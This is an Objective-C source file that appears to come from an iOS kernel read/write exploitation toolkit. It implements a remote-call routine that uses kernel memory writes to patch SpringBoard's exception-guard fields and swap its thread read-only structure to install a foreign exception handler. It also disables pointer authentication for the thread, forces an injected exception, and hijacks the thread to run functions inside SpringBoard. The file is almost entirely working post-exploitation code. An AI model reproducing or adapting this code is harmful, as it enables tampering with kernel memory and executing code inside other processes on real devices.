        @"RC DUO GUARD_SNAPSHOT ready=%d exact_writes=%d socket=%d monotonic=%d task=0x%016llx thread=0x%016llx info_addr=0x%016llx code_addr=0x%016llx original_info=0x%016llx original_code=0x%016llx restore_info=0x%016llx restore_code=0x%016llx target_info=0x%016llx target_code=0x%016llx",
        guardSnapshotReady, exactGuardWrites, krw_uses_socket_carrier(),
        guardMonotonic, targetTask, targetThread, machInfoAddress,
        codeAddress, originalMachInfo, originalCode, restoreMachInfo,
        restoreCode, machInfo, guardCode);
    if (!guardSnapshotReady) {
        operationError = RCError(67,
            @"guard exception fields were not monotonic on H18");
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO TARGET pid=%d proc=0x%016llx task=0x%016llx thread=0x%016llx tro=0x%016llx ctid=0x%x list=head-oldest",
        springBoardPID, targetProc, targetTask, targetThread, targetTro,
        targetCtid);

    exceptionPort = RCCreateExceptionPort(&operationError);
    if (!MACH_PORT_VALID(exceptionPort)) goto cleanup;
    // Resolving each candidate costs several restored ANE reads. One live
    // candidate is enough now that the blocked helper stack uses an exact
    // retarget store rather than H18's unsigned max carrier.
    enum { RCDummyCandidateCount = 1 };
    mach_port_t candidateMach[RCDummyCandidateCount] = {0};
    uint64_t candidateThread[RCDummyCandidateCount] = {0};
    uint64_t candidateTro[RCDummyCandidateCount] = {0};
    kern_return_t kr = KERN_FAILURE;
    int selectedCandidate = -1;
    for (unsigned candidate = 0; candidate < RCDummyCandidateCount;
         ++candidate) {
        NSError *candidateError = nil;
        kr = thread_create(mach_task_self(), &candidateMach[candidate]);
        BOOL resolved = kr == KERN_SUCCESS &&
            RCResolvePortKobject(selfTask, candidateMach[candidate],
                                 &candidateThread[candidate],
                                 &candidateError) &&
            RCReadPointer(candidateThread[candidate] + o->thread_t_tro,
                          &candidateTro[candidate],
                          &candidateError, @"dummy thread_ro");
        if (resolved) {
            selectedCandidate = (int)candidate;
            break;
        }
        if (!resolved && candidateError) operationError = candidateError;
    }
    if (selectedCandidate >= 0) {
        dummyThreadMach = candidateMach[selectedCandidate];
        dummyThread = candidateThread[selectedCandidate];
        dummyTro = candidateTro[selectedCandidate];
        RCLog(logger,
            @"RC DUO DUMMY candidate=%d/%d tro=0x%016llx target=0x%016llx ordering=exact-no-order",
            selectedCandidate + 1, RCDummyCandidateCount, dummyTro, targetTro);
    }
    for (unsigned candidate = 0; candidate < RCDummyCandidateCount;
         ++candidate) {
        if ((int)candidate == selectedCandidate ||
            !MACH_PORT_VALID(candidateMach[candidate])) continue;
        thread_terminate(candidateMach[candidate]);
        mach_port_deallocate(mach_task_self(), candidateMach[candidate]);
    }
    if (!MACH_PORT_VALID(dummyThreadMach)) {
        if (!operationError) operationError = RCError(42,
            @"dummy thread could not be resolved for the TRO dance");
        goto cleanup;
    }

    void *getpidSymbol = dlsym(RTLD_DEFAULT, "getpid");
    if (!getpidSymbol) {
        operationError = RCError(45, @"dlsym(getpid) failed");
        goto cleanup;
    }
    intptr_t getpidSlide = 0;
    if (!RCDyldSlideForAddress(getpidSymbol, &getpidSlide) ||
        getpidSlide < 0 || (uint64_t)getpidSlide > UINT32_MAX ||
        (uint32_t)getpidSlide != selfSharedCacheSlide) {
        operationError = RCError(45, [NSString stringWithFormat:
            @"local shared-cache slide mismatch: dyld=0x%llx task=0x%x",
            (uint64_t)getpidSlide, selfSharedCacheSlide]);
        goto cleanup;
    }
    if (localPACSigning) {
        if (!RCPreparePACSigner(selfTask, targetRopKey, targetJopKey,
                                &pacSigner, &operationError)) {
            goto cleanup;
        }
    } else {
        RCLog(logger,
              @"RC DUO PAC_SIGNER prepared=0 local_pac=0 mode=no-ptrauth");
    }
    pacSigner.localSharedCacheSlide = selfSharedCacheSlide;
    pacSigner.targetSharedCacheSlide = targetSharedCacheSlide;
    uint64_t targetGetpid = 0;
    if (!RCDuoTranslateSharedCacheAddress(
            &pacSigner, (uint64_t)(uintptr_t)getpidSymbol, YES,
            &targetGetpid, &operationError, @"getpid")) goto cleanup;
    RCLog(logger,
          @"RC DUO PAC prepared thread=0x%016llx cooperative=%d self_slide=0x%08x target_slide=0x%08x target_getpid=0x%016llx",
          pacSigner.kernelThread, localPACSigning ? 1 : 0, selfSharedCacheSlide,
          targetSharedCacheSlide, targetGetpid);
    if ([NSProcessInfo.processInfo.arguments
            containsObject:@"--rc-worker-getpid-preflight"]) {
        if (!localPACSigning) {
            operationError = RCError(69,
                @"--rc-worker-getpid-preflight requires local PAC signing");
            goto cleanup;
        }
        uint64_t signedPC = 0, signedLR = 0;
        if (!RCExecutePACSigner(&pacSigner,
                targetGetpid,
                UINT64_C(0x7481000000000000),
                UINT64_C(0x401), UINT64_C(0x77d3000000000000),
                &signedPC, &signedLR, &operationError)) goto cleanup;
        RCLog(logger,
              @"RC DUO TARGET_PREFLIGHT pass=1 signed_pc=0x%016llx signed_lr=0x%016llx springboard_mutated=0",
              signedPC, signedLR);
        success = YES;
        goto cleanup;
    }

    /* ForceQuit's session model disables cross-task pointer authentication
     * before the first exception. On this exact arm64e.x1 kernel, both state
     * conversion directions test thread+0x100 bit 0 and emit/accept a
     * canonical ARM_THREAD_STATE64 with NO_PTRAUTH. That makes the original
     * exception snapshot replayable and avoids forging a kernel-signed PC.
     * Keep the bit for this SpringBoard thread's lifetime so another launch
     * on the same boot can use the same proven state mode. */
    if (!RCDuoEnableNoPtrauthThreadState(
            targetThread, targetOriginalMachineFlagsWord,
            logger, &operationError)) goto cleanup;
    targetNoPtrauthEnabled = YES;

    // Terminus clears MP_FATAL/MP_CORPSE before it arms any thread, so this is
    // intentionally an exact (potentially decreasing) update. Preserve the
    // neighboring task field and mutate SpringBoard only after the signer,
    // dummy thread, and exception port are all prepared.
    guardPatched = YES;
    if (!RCWrite64(guardWordAddress, deliverGuardWord, &operationError,
                   @"task_exc_guard delivery")) goto cleanup;
    uint64_t guardReadback = 0;
    if (!RCRead64(guardWordAddress, &guardReadback, &operationError,
                  @"task_exc_guard delivery readback") ||
        guardReadback != deliverGuardWord) {
        if (!operationError) operationError = RCError(66,
            [NSString stringWithFormat:
                @"task_exc_guard readback mismatch: got=0x%016llx expected=0x%016llx",
                guardReadback, deliverGuardWord]);
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO GUARD address=0x%016llx original=0x%016llx deliver=0x%016llx",
        guardWordAddress, originalGuardWord, deliverGuardWord);

    // Prepare and verify every target-thread field before the TRO swap.  Once
    // exception actions are installed the old threads_ro allocation may be
    // retired, so no slow read is allowed between helper completion and AST.
    if (!RCWriteMonotonicMax64(machInfoAddress, machInfo, &operationError,
                   @"thread mach_exc guard type")) goto cleanup;
    guardFieldsPatched = YES;
    if (!RCWriteMonotonicMax64(codeAddress, guardCode, &operationError,
                   @"thread mach_exc guard code")) goto cleanup;
    uint64_t armedMachInfo = 0, armedCode = 0;
    if (!RCRead64(machInfoAddress, &armedMachInfo, &operationError,
                  @"thread mach_exc guard type readback") ||
        !RCRead64(codeAddress, &armedCode, &operationError,
                  @"thread mach_exc guard code readback") ||
        armedMachInfo != machInfo || armedCode != guardCode) {
        if (!operationError) operationError = RCError(64,
            [NSString stringWithFormat:
                @"thread guard-field readback mismatch: info=0x%016llx/0x%016llx code=0x%016llx/0x%016llx",
                armedMachInfo, machInfo, armedCode, guardCode]);
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO INJECT fields_ready=1 info=0x%016llx code=0x%016llx",
        armedMachInfo, armedCode);

    if (!RCReadSessionEnd(&operationError,
                          @"remote-call discovery")) goto cleanup;
    readSessionOpen = NO;

    // In particular, drain the model that read targetTro+exc_actions before
    // thread_set_exception_ports can retire that threads_ro allocation.
    if (!RCQuiesceTransport(kRCDuoHelperTransportTimeoutMs, logger, &operationError, @"pre-tro")) {
        goto cleanup;
    }

    RCDuoTROPostWakePlan postWake = {
        .triggerAddress = astWordAddress,
        .triggerValue = astWord,
        .restoreAddress = { machInfoAddress, codeAddress },
        .restoreValue = { restoreMachInfo, restoreCode },
    };
    if (!RCSetExceptionPortWithTRODance(
            selfTask, targetTask, targetThread,
            targetTro,
            targetCtid,
            dummyThreadMach, dummyThread, dummyTro, masks, exceptionPort,
            EXCEPTION_STATE | MACH_EXCEPTION_CODES,
            ARM_THREAD_STATE64, &postWake,
            &actionsMayBeInstalled, &dummyMutexSafe, NULL,
            logger, &operationError)) goto cleanup;
    actionsMayBeInstalled = YES;
    // The worker issues AST_GUARD only after the exception action is live;
    // the validated exception message is the authoritative completion proof.
    injectionPatched = YES;
    RCLog(logger, @"RC DUO INJECT ast=0x%x code=0x%016llx state=issued",
          RCASTGuard, guardCode);

    if (!RCWaitException(exceptionPort, &firstException, 10000,
                         &operationError, @"SpringBoard EXC_GUARD")) {
        goto cleanup;
    }
    firstExceptionReceived = YES;
    gRCDuoHeldSinceNs = clock_gettime_nsec_np(CLOCK_UPTIME_RAW);
    if (!RCExceptionIsInjectedGuard(&firstException, guardCode)) {
        operationError = RCError(65, [NSString stringWithFormat:
            @"first trap was not the injected EXC_GUARD: exception=%u code=0x%016llx",
            firstException.exception,
            firstException.codeCount ? firstException.code[0] : 0]);
        goto cleanup;
    }
    if (!RCDuoWorkerIOTRORestore(gRCDuoWorkerIO,
                                  &operationError)) goto cleanup;
    postWakeRestored = YES;
    guardFieldsPatched = NO;
    injectionPatched = NO;
    RCLog(logger,
        @"RC DUO TRAP exception=%u pc=0x%016llx lr=0x%016llx sp=0x%016llx flags=0x%x",
        firstException.exception, firstException.state.pc,
        firstException.state.lr, firstException.state.sp,
        firstException.state.flags);
    if (!targetNoPtrauthEnabled ||
        !(firstException.state.flags & RCArmThreadState64NoPtrauth) ||
        !firstException.state.pc ||
        firstException.state.pc > kDuoUserVAMask ||
        !firstException.state.sp ||
        firstException.state.sp > kDuoUserVAMask) {
        operationError = RCError(168, [NSString stringWithFormat:
            @"target did not deliver canonical NO_PTRAUTH state: pc=0x%016llx sp=0x%016llx flags=0x%x",
            firstException.state.pc, firstException.state.sp,
            firstException.state.flags]);
        goto cleanup;
    }
    if (KRWDuoRemoteCallCurrentTarget() ==
            KRWDuoRemoteCallTarget24A446H18Phone14 && !readSessionOpen) {
        /* Terminus PR #22: the A15's exact 64-bit option write loads a fresh
         * maxq model and leaves it resident for the 1.5 s visibility timeout.
         * With the read session open, every exception-reply options write
         * takes the observed (readback-verified) route with immediate
         * unload, which keeps the run inside SpringBoard's watchdog window.
         * The target is already parked in the exception here. */
        if (!RCReadSessionBegin(&operationError,
                                @"remote-call A15 reply writes")) {
            goto cleanup;
        }
        readSessionOpen = YES;
        RCLog(logger, @"RC DUO BULK_SESSION opened=1 purpose=a15-reply-writes");
    }

    RCDuoThreadState callState = firstException.state;
    uint64_t signedPC = 0, signedLR = 0;
    BOOL noPtrauthDispatch =
        (callState.flags & RCArmThreadState64NoPtrauth) != 0;
    if (noPtrauthDispatch) {
        signedPC = targetGetpid;
        signedLR = UINT64_C(0x401);
    } else {
        uint64_t pcModifier = RCBlendDiscriminator(
            callState.flags, UINT64_C(0x7481000000000000));
        uint64_t lrModifier = RCBlendDiscriminator(
            callState.flags, UINT64_C(0x77d3000000000000));
        if (!RCExecutePACSigner(
                &pacSigner, targetGetpid, pcModifier,
                UINT64_C(0x401), lrModifier, &signedPC, &signedLR,
                &operationError)) goto cleanup;
    }
    callState.flags &= ~(RCArmThreadState64IBSignedLR |
                         RCArmThreadState64KernelSignedPC |
                         RCArmThreadState64KernelSignedLR);
    callState.pc = signedPC;
    callState.lr = signedLR;
    if (!RCDuoTargetCheck(logger, &operationError, @"dispatch")) goto cleanup;
    if (!RCPrepareCrossProcessExceptionReply(
            targetThread, targetOriginalOptions, @"dispatch", logger,
            &operationError)) goto cleanup;
    RCLog(logger,
          @"RC DUO DISPATCH mode=%@ pc=0x%016llx lr=0x%016llx post_trap_krw=options-clear",
          noPtrauthDispatch ? @"no-ptrauth" : @"signed",
          signedPC, signedLR);
    memset(callState.x, 0, 8 * sizeof(callState.x[0]));
    if (!RCReplyException(&firstException, &callState, &operationError,
                          @"SpringBoard getpid")) goto cleanup;
    firstExceptionReplied = YES;

    // Once execution has been dispatched, this port must remain actively
    // serviced until the target parks at the return sentinel.
    if (!RCDuoWaitReturn(exceptionPort, &returnException, logger,
                         &operationError, @"SpringBoard getpid return")) {
        goto cleanup;
    }
    returnExceptionReceived = YES;
    pid_t observedPID = (pid_t)returnException.state.x[0];
    BOOL validReturnTrap = returnException.exception == EXC_BAD_ACCESS &&
        returnException.codeCount >= 2 && returnException.code[1] == 0x401;
    RCLog(logger,
        @"RC DUO RETURN exception=%u code0=0x%016llx code1=0x%016llx pc=0x%016llx x0=0x%016llx valid=%d",
        returnException.exception,
        returnException.codeCount ? returnException.code[0] : 0,
        returnException.codeCount >= 2 ? returnException.code[1] : 0,
        returnException.state.pc, returnException.state.x[0], validReturnTrap);

    BOOL pendingActive = YES;
    BOOL overlayPassed = !(runOverlay || runFiveIcon || runMemoryProbe ||
                            runGeneralSession);
    RCDuoThreadState phaseOriginalState = firstException.state;
    if ((runOverlay || runFiveIcon || runMemoryProbe || runGeneralSession) &&
        validReturnTrap && observedPID == springBoardPID) {
        if (runOverlay) {
            overlayPassed = RCDuoRunOverlay(
                &pacSigner, targetThread, targetOriginalOptions, exceptionPort,
                &returnException, &pendingActive, progress, logger,
                &operationError);
        } else if (runFiveIcon) {
            overlayPassed = RCDuoRunFiveIconDemo(
                &pacSigner, targetThread, targetOriginalOptions, exceptionPort,
                &returnException, &pendingActive, logger, &operationError);
        } else if (runGeneralSession) {
            if (KRWDuoRemoteCallCurrentTarget() ==
                    KRWDuoRemoteCallTarget24B156A13) {
                RCLog(logger,
                      @"RC DUO A13 TARGET_OPTIONS snapshot=0x%016llx normal=0x%016llx",
                      (unsigned long long)targetOriginalOptions,
                      (unsigned long long)kRCDuoA13TargetOptionsNormal);
                targetOriginalOptions = kRCDuoA13TargetOptionsNormal;
            }
            overlayPassed = RCDuoGeneralSessionLoop(
                &pacSigner, targetThread, targetOriginalOptions, exceptionPort,
                &returnException, &pendingActive, observedPID, logger,
                &operationError);
        } else {
            overlayPassed = RCDuoRunMemoryProbe(
                &pacSigner, targetThread, targetOriginalOptions, exceptionPort,
                &returnException, &pendingActive, logger, &operationError);
        }
    } else if ((runOverlay || runFiveIcon || runMemoryProbe ||
                runGeneralSession) && !operationError) {
        operationError = RCError(46, [NSString stringWithFormat:
            @"remote getpid preflight returned %d, expected %d",
            observedPID, springBoardPID]);
    }
    returnExceptionReplied = !pendingActive;
    if (pendingActive) {
        returnExceptionReceived = YES;
        validReturnTrap = returnException.exception == EXC_BAD_ACCESS &&
            returnException.codeCount >= 2 &&
            returnException.code[1] == UINT64_C(0x401);
        firstException.state = phaseOriginalState;
    } else {
        returnExceptionReceived = NO;
        validReturnTrap = NO;
    }

    // A second GUARD exception means the kernel rejected the modified first
    // reply. Never send the first exception's state as the reply to that
    // different exception. A normal 0x401 return trap gets the exact original
    // NO_PTRAUTH snapshot captured after the target machine flag was enabled.
    if (!pendingActive) goto cleanup;
    RCDuoThreadState restoreState = validReturnTrap ?
        firstException.state : returnException.state;
    if (validReturnTrap &&
        (!(restoreState.flags & RCArmThreadState64NoPtrauth) ||
         !restoreState.pc || restoreState.pc > kDuoUserVAMask ||
         !restoreState.sp || restoreState.sp > kDuoUserVAMask)) {
        operationError = RCError(168,
            @"final restore state was not the canonical NO_PTRAUTH snapshot");
        goto cleanup;
    }
    if (!RCDuoTargetCheck(logger, &operationError, @"restore")) goto cleanup;
    if (!RCWrite64(guardWordAddress, originalGuardWord, &operationError,
                   @"task_exc_guard restore")) goto cleanup;
    guardPatched = NO;
    if (!RCPrepareCrossProcessExceptionReply(
            targetThread, targetOriginalOptions, @"restore", logger,
            &operationError)) goto cleanup;
    RCLog(logger,
          @"RC DUO RESTORE fields=exact state=%@ handler=retained",
          validReturnTrap ? @"no-ptrauth-first-exception" :
                            @"second-exception-verbatim");
    if (!RCReplyException(&returnException, &restoreState, &operationError,
                          @"SpringBoard original state")) goto cleanup;
    returnExceptionReplied = YES;

    /* A rejected state reply re-delivers the 0x401 fault immediately. Keep
     * servicing the port long enough to prove that SpringBoard actually left
     * exception delivery instead of declaring success and causing a respring. */
    RCDuoExceptionMessage repeatedException = {0};
    if (RCWaitException(exceptionPort, &repeatedException, 750, NULL,
                        @"SpringBoard restore verification")) {
        returnException = repeatedException;
        returnExceptionReceived = YES;
        returnExceptionReplied = NO;
        operationError = RCError(169, [NSString stringWithFormat:
            @"final restore was rejected: exception=%u code0=0x%016llx code1=0x%016llx pc=0x%016llx",
            repeatedException.exception,
            repeatedException.codeCount ? repeatedException.code[0] : 0,
            repeatedException.codeCount >= 2 ? repeatedException.code[1] : 0,
            repeatedException.state.pc]);
        goto cleanup;
    }
    RCLog(logger, @"RC DUO RESTORE verified=1 repeat_exception=0");

    // All objects targeted by delayed models (dummy and PAC helpers included)
    // remain alive until this drain completes.  SpringBoard is already running
    // again, so an unload backlog cannot strand its oldest thread.
    if (!RCQuiesceTransport(kRCDuoHelperTransportTimeoutMs, logger, &operationError,
                            @"post-target-resume")) goto cleanup;
    postTargetQuiesced = YES;

    if (!validReturnTrap) {
        operationError = RCError(61, [NSString stringWithFormat:
            @"remote dispatch did not reach 0x401: exception=%u code0=0x%016llx code1=0x%016llx",
            returnException.exception,
            returnException.codeCount ? returnException.code[0] : 0,
            returnException.codeCount >= 2 ? returnException.code[1] : 0]);
        goto cleanup;
    }
    RCLog(logger, @"RC DUO RESULT function=getpid value=%d expected=%d",
          observedPID, springBoardPID);

    if (observedPID != springBoardPID) {
        operationError = RCError(46, [NSString stringWithFormat:
            @"remote getpid returned %d, expected %d", observedPID,
            springBoardPID]);
        goto cleanup;
    }
    if ((runOverlay || runFiveIcon || runMemoryProbe || runGeneralSession) &&
        !overlayPassed) {
        if (!operationError)
            operationError = RCError(167, runGeneralSession ?
                @"Duo general session failed" :
                (runMemoryProbe ? @"Duo memory probe failed" :
                 (runFiveIcon ? @"Duo five-icon demo failed" :
                                @"Duo RemoteCall overlay failed")));
        goto cleanup;
    }
    if (remotePID) *remotePID = observedPID;
    RCLog(logger,
        @"RC DUO PASS function=%@ pid=%d thread=0x%016llx restore=state,fields,task-guard handler=retained replaceable_same_boot=1",
        runGeneralSession ? @"general-session" :
        (runMemoryProbe ? @"memory-probe" :
         (runFiveIcon ? @"five-icon" : (runOverlay ? @"remote-call" : @"getpid"))),
        observedPID, targetThread);
    success = YES;

cleanup:
    if (readSessionOpen) {
        NSError *sessionError = nil;
        if (RCReadSessionEnd(&sessionError,
                             @"remote-call cleanup")) {
            readSessionOpen = NO;
        } else if (!operationError) {
            operationError = sessionError;
        }
    }
    if (gRCDuoWorkerIO && gRCDuoWorkerIO->postWakeScriptSequence &&
        !postWakeRestored) {
        NSError *restoreError = nil;
        if (RCDuoWorkerIOTRORestore(gRCDuoWorkerIO, &restoreError)) {
            postWakeRestored = YES;
            injectionPatched = NO;
            guardFieldsPatched = NO;
        } else if (!operationError) {
            operationError = restoreError;
        }
    }
    targetParked =
        (firstExceptionReceived && !firstExceptionReplied) ||
        (returnExceptionReceived && !returnExceptionReplied);
    // A SpringBoard that exited took its thread, task and handler with it.
    // Everything below that would restore them writes to freed kernel memory.
    // Before the first trap there is nothing to skip for: the worker script
    // owns the target then.
    const BOOL targetGone = firstExceptionReceived && RCDuoTargetGone();
    if (targetGone) {
        RCLog(logger,
              @"RC DUO CLEANUP target_gone=1 pid=%d target_writes=skipped",
              (int)springBoardPID);
        targetParked = NO;
        guardPatched = NO;
        guardFieldsPatched = NO;
        firstExceptionReplied = YES;
        returnExceptionReplied = YES;
    }
    // Once AST has been issued, an absent trap is not recoverable through the
    // slow carrier: the target may consume the bit while a read is in flight.
    // If a trap did arrive, the kernel-provided state below is the recovery.
    if (injectionPatched && !targetParked) {
        RCLog(logger,
            @"RC DUO CLEANUP target_quarantined=1 reason=not-parked ast_armed=1 reboot_required=1");
    }

    if (!injectionPatched && guardFieldsPatched &&
        (targetParked || !actionsMayBeInstalled)) {
        BOOL fieldsRestored =
            RCWrite64(machInfoAddress, restoreMachInfo, NULL,
                      @"cleanup mach_exc info") &&
            RCWrite64(codeAddress, restoreCode, NULL,
                      @"cleanup mach_exc code");
        if (fieldsRestored) guardFieldsPatched = NO;
    }
    if (!injectionPatched && guardPatched &&
        (targetParked || !actionsMayBeInstalled) &&
        !(firstExceptionReceived && !firstExceptionReplied &&
          !returnExceptionReceived)) {
        if (RCWrite64(guardWordAddress, originalGuardWord, NULL,
                      @"cleanup task_exc_guard")) {
            guardPatched = NO;
            RCLog(logger, @"RC DUO CLEANUP guard_restored=1 exact_store=1");
        } else {
            RCLog(logger,
                  @"RC DUO CLEANUP guard_restore_failed=1 reboot_required=1");
        }
    }

    // Upstream's normal successful teardown clears the live action through
    // XNU with a null port and verifies the selected action entries. Only fall
    // back to the reboot latch when that proof is unavailable or fails.
    if (actionsMayBeInstalled && success && !targetGone && !targetParked &&
        !injectionPatched && !gRCDuoHelperQuarantined) {
        NSError *clearError = nil;
        if (RCClearTargetExceptionAction(
                selfTask, targetProc, targetTask, targetThread,
                targetCtid, dummyThreadMach, dummyThread, masks,
                logger, &clearError)) {
            uint64_t restoredFlags = inheritedStaleActions ?
                targetOriginalMachineFlagsWord &
                    ~(uint64_t)RCArmMachineThreadDisableUserJOP :
                targetOriginalMachineFlagsWord;
            uint64_t flagsReadback = 0;
            NSError *flagsError = nil;
            BOOL flagsRestored =
                RCWrite64(targetThread + o->thread_machine_flags,
                          restoredFlags, &flagsError,
                          @"target machine flags restore") &&
                RCRead64(targetThread + o->thread_machine_flags,
                         &flagsReadback, &flagsError,
                         @"target machine flags restore readback") &&
                flagsReadback == restoredFlags;
            actionsMayBeInstalled = NO;
            if (flagsRestored) {
                targetNoPtrauthEnabled = NO;
                RCLog(logger,
                    @"RC DUO HANDLER machine_flags=0x%016llx restored=1",
                    restoredFlags);
            } else {
                machineFlagsLeft = YES;
                gRCDuoCleanupRequiresReboot = YES;
                gRCDuoCleanupRebootTargetPID = springBoardPID;
                RCLog(logger,
                    @"RC DUO CLEANUP machine_flags_restore_failed=%@ reboot_required=1",
                    flagsError.localizedDescription ?: @"unknown");
            }
        } else {
            RCLog(logger, @"RC DUO CLEANUP handler_clear_failed=%@",
                  clearError.localizedDescription ?: @"unknown");
        }
    }

    // thread_set_exception_ports may replace and retire the captured threads_ro
    // allocation.  Never write targetTro+exc_actions after helper completion;
    // retain the live receive right until reboot instead.
    gRCDuoCleanupReopenSuffices = NO;
    if (actionsMayBeInstalled && !targetGone) {
        gRCDuoCleanupRequiresReboot = YES;
        gRCDuoCleanupRebootTargetPID = springBoardPID;
        RCLog(logger,
              @"RC DUO CLEANUP target_handler_retained=1 reason=threads-ro-rotated reboot_required=1 pid=%d",
              springBoardPID);
    }
    if (gRCDuoHelperQuarantined) {
        gRCDuoCleanupRequiresReboot = YES;
        gRCDuoCleanupRebootTargetPID = springBoardPID;
        RCLog(logger,
              @"RC DUO CLEANUP helper_quarantined=1 reboot_required=1 pid=%d",
              springBoardPID);
    }
    if (!success && firstExceptionReceived && !firstExceptionReplied) {
        NSError *replyError = nil;
        if (!RCPrepareCrossProcessExceptionReply(
                targetThread, targetOriginalOptions, @"failure-first",
                logger, &replyError) ||
            !RCReplyException(&firstException, &firstException.state,
                              &replyError, @"failure restore")) {
            RCLog(logger, @"RC DUO CLEANUP reply_failed=%@",
                  replyError.localizedDescription ?: @"unknown");
        } else {
            firstExceptionReplied = YES;
            targetParked = NO;
        }
    }
    if (!success && returnExceptionReceived && !returnExceptionReplied) {
        NSError *replyError = nil;
        const RCDuoThreadState *failureState =
            (targetNoPtrauthEnabled && firstExceptionReceived &&
             (firstException.state.flags &
              RCArmThreadState64NoPtrauth)) ?
                &firstException.state : &returnException.state;
        if (RCPrepareCrossProcessExceptionReply(
                targetThread, targetOriginalOptions, @"failure-return",
                logger, &replyError) &&
            RCReplyException(&returnException, failureState,
                             &replyError, @"return failure restore")) {
            returnExceptionReplied = YES;
            targetParked = NO;
            RCLog(logger,
                @"RC DUO CLEANUP return_restored=%@",
                failureState == &firstException.state ?
                    @"no-ptrauth-original" : @"delivered-state");
        } else {
            RCLog(logger, @"RC DUO CLEANUP return_reply_failed=%@",
                  replyError.localizedDescription ?: @"unknown");
        }
    }
    if (!injectionPatched && guardPatched && !targetParked) {
        if (RCWrite64(guardWordAddress, originalGuardWord, NULL,
                      @"post-reply cleanup task_exc_guard")) {
            guardPatched = NO;
            RCLog(logger, @"RC DUO CLEANUP guard_restored=1 exact_store=1");
        } else {
            RCLog(logger,
                  @"RC DUO CLEANUP guard_restore_failed=1 reboot_required=1");
        }
    }
    if (pacSigner.optionsMarked && !targetParked) {
        if (RCWrite64(pacSigner.kernelThread + o->thread_options,
                      pacSigner.originalOptions, NULL,
                      @"cleanup PAC helper options")) {
            pacSigner.optionsMarked = NO;
        }
    }

    BOOL helperReleaseSafe = postTargetQuiesced;
    BOOL helpersReleased = YES;
    if (!targetParked && !helperReleaseSafe &&
        (MACH_PORT_VALID(dummyThreadMach) ||
         MACH_PORT_VALID(pacSigner.thread))) {
        helperReleaseSafe = RCQuiesceTransport(
            kRCDuoHelperTransportTimeoutMs, logger, NULL, @"cleanup-helpers");
    }
    if (MACH_PORT_VALID(selfThreadMach)) {
        mach_port_deallocate(mach_task_self(), selfThreadMach);
    }
    if (MACH_PORT_VALID(dummyThreadMach)) {
        if (dummyMutexSafe && helperReleaseSafe &&
            RCDuoUnhideDummy(dummyThread, logger)) {
            thread_terminate(dummyThreadMach);
            mach_port_deallocate(mach_task_self(), dummyThreadMach);
        } else {
            helpersReleased = NO;
            RCLog(logger,
                @"RC DUO CLEANUP dummy_quarantined=1 reason=mutex-or-unload-unproven reboot_required=1");
        }
    }
    if (MACH_PORT_VALID(pacSigner.thread)) {
        if (helperReleaseSafe && !pacSigner.optionsMarked) {
            RCDestroyPACSigner(&pacSigner);
        } else {
            helpersReleased = NO;
            RCLog(logger,
                  @"RC DUO CLEANUP pac_signer_quarantined=1 reboot_required=1");
            RCDuoParkPACSigner(&pacSigner, logger);
        }
    }
    // Everything but the handler was put back. The handler's receive right goes
    // with this process, and the next one's session replaces the dead handler:
    // seen on an iPhone18,2, same SpringBoard, new Terminus process.
    gRCDuoCleanupReopenSuffices = success && helpersReleased && !machineFlagsLeft &&
        !gRCDuoHelperQuarantined && !targetParked && !injectionPatched &&
        !guardPatched && !guardFieldsPatched;
    if (!actionsMayBeInstalled) RCDestroyPort(exceptionPort);
    if (!success && error) {
        *error = operationError ?: RCError(99, @"Duo RemoteCall failed");
    }
    if (!success) {
        RCLog(logger, @"RC DUO FAIL error=%@",
              operationError.localizedDescription ?: @"unknown");
    }
    return success;
}

static void *RCDuoGeneralThreadMain(void *argument) {
    (void)argument;
    NSError *error = nil;
    /* Match the proven one-shot path and target the process's first/main
     * thread. The non-main second-thread target is the path that failed at
     * the post-wake trigger. */
    BOOL ok = RCRunDuoRemoteCall(NO, NO, NO, YES, NO,
                                 gRCDuoGeneral.targetProcessName, nil, NULL,
                                 gRCDuoGeneralLogger, &error);

    pthread_mutex_lock(&gRCDuoGeneral.mutex);
    if (!gRCDuoGeneral.everReady) {
        gRCDuoGeneral.failed = YES;
        RCDuoGeneralStoreErrorLocked(error ? (int)error.code : 194, error);
    }
    atomic_store(&gRCDuoGeneralStartStalled, NO);
    gRCDuoGeneral.threadStarted = NO;
    gRCDuoGeneral.active = NO;
    gRCDuoGeneral.ready = NO;
    pthread_cond_broadcast(&gRCDuoGeneral.cond);
    pthread_mutex_unlock(&gRCDuoGeneral.mutex);
    (void)ok;
    return NULL;
}

BOOL krw_duo_general_session_start(krw_log_block_t logger,
                                   NSError **error) {
    return krw_duo_general_session_start_for_process("SpringBoard", logger, error);
}

enum {
    kRCDuoGeneralStartTimeoutSeconds = 90,
    kRCDuoGeneralStartLogIntervalSeconds = 15,
    kRCDuoGeneralStopTimeoutSeconds = 20,
};

static BOOL RCDuoGeneralDeadlineAfterSeconds(time_t seconds,
                                             struct timespec *out) {
    struct timespec now = {0};
    if (clock_gettime(CLOCK_REALTIME, &now) != 0) return NO;
    *out = (struct timespec){ .tv_sec = now.tv_sec + seconds,
                              .tv_nsec = now.tv_nsec };
    return YES;
}

static BOOL RCDuoGeneralDeadlinePassed(const struct timespec *deadline) {
    struct timespec now = {0};
    if (clock_gettime(CLOCK_REALTIME, &now) != 0) return NO;
    return now.tv_sec > deadline->tv_sec ||
        (now.tv_sec == deadline->tv_sec && now.tv_nsec >= deadline->tv_nsec);
}

BOOL krw_duo_general_session_start_stalled(void) {
    return atomic_load(&gRCDuoGeneralStartStalled);
}

BOOL krw_duo_general_session_start_for_process(const char *processName,
                                               krw_log_block_t logger,
                                               NSError **error) {
    pthread_once(&gRCDuoGeneralInitOnce, RCDuoGeneralInitOnce);
    pthread_mutex_lock(&gRCDuoGeneral.apiMutex);
    pthread_mutex_lock(&gRCDuoGeneral.mutex);
    if (gRCDuoGeneral.threadStarted || gRCDuoGeneral.active) {
        pthread_mutex_unlock(&gRCDuoGeneral.mutex);
        pthread_mutex_unlock(&gRCDuoGeneral.apiMutex);
        if (error) *error = RCError(190,
            @"a Duo general session is already running");
        return NO;
    }
    gRCDuoGeneral.threadStarted = YES;
    gRCDuoGeneral.everReady = NO;
    gRCDuoGeneral.ready = NO;
    gRCDuoGeneral.failed = NO;
    gRCDuoGeneral.active = NO;
    gRCDuoGeneral.stop = NO;
    gRCDuoGeneral.commandPending = NO;
    gRCDuoGeneral.commandDone = NO;
    gRCDuoGeneral.commandOK = NO;
    gRCDuoGeneral.livePump = NO;
    gRCDuoGeneral.livePumpMs = 25;
